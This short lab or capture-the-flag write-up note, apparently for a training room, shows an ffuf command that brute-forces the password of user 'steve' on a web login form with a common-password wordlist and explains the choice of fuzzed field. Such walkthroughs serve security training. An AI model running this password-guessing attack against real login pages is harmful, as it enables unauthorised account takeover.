
## task 3

ffuf -w /usr/share/wordlists/SecLists/Passwords/Common-Credentials/10-million-password-list-top-100.txt -X POST -d "username=steve&password=FUZZ" -H "Content-Type: application/x-www-form-urlencoded" -u http://10.10.212.112/customers/login -fc 200


Since there are only three usernames I change the username (w1) to Steve and password (W2) to FUZZ in order to hack the password